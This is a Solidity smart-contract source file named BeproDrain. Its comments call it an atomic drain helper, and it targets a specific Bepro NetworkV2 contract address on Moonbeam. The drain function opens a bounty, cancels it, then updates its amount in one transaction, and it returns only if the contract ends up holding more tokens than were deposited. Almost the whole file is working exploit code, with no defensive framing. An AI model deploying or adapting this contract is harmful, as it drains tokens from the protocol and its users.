// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface INetworkV2 {
    function bountiesIndex() external view returns (uint256);
    function openBounty(
        uint256 tokenAmount,
        address transactional,
        address rewardToken,
        uint256 rewardAmount,
        uint256 fundingAmount,
        string calldata cid,
        string calldata title,
        string calldata repoPath,
        string calldata branch,
        string calldata githubUser
    ) external;
    function cancelBounty(uint256 id) external;
    function updateBountyAmount(uint256 id, uint256 newTokenAmount) external;
}

/// @title EX-385 Moonbeam Bepro NetworkV2 atomic drain helper
/// @notice Pulls N BEPRO from the caller, executes openBounty -> cancelBounty ->
///         updateBountyAmount(id, 1) atomically against Moonbeam NetworkV2
///         0xa9938c8712552Fe0b5312547fA96Ad9f14d58d3C, and returns all BEPRO to the caller.
contract BeproDrain {
    address public constant BEPRO = 0x4EdF8E0778967012D46968ceadb75436d0426f88;
    address public constant NETWORK = 0xa9938c8712552Fe0b5312547fA96Ad9f14d58d3C;

    function drain(uint256 n) external {
        require(IERC20(BEPRO).transferFrom(msg.sender, address(this), n), "pull failed");
        require(IERC20(BEPRO).approve(NETWORK, type(uint256).max), "approve failed");

        uint256 id = INetworkV2(NETWORK).bountiesIndex() + 1;
        INetworkV2(NETWORK).openBounty(
            n,
            BEPRO,
            address(0),
            0,
            0,
            "ex385-drain-cid",
            "ex385-drain",
            "bepro-network",
            "main",
            "execution-campaign"
        );
        INetworkV2(NETWORK).cancelBounty(id);
        INetworkV2(NETWORK).updateBountyAmount(id, 1);

        uint256 bal = IERC20(BEPRO).balanceOf(address(this));
        require(bal > n, "no profit");
        require(IERC20(BEPRO).transfer(msg.sender, bal), "return failed");
    }
}
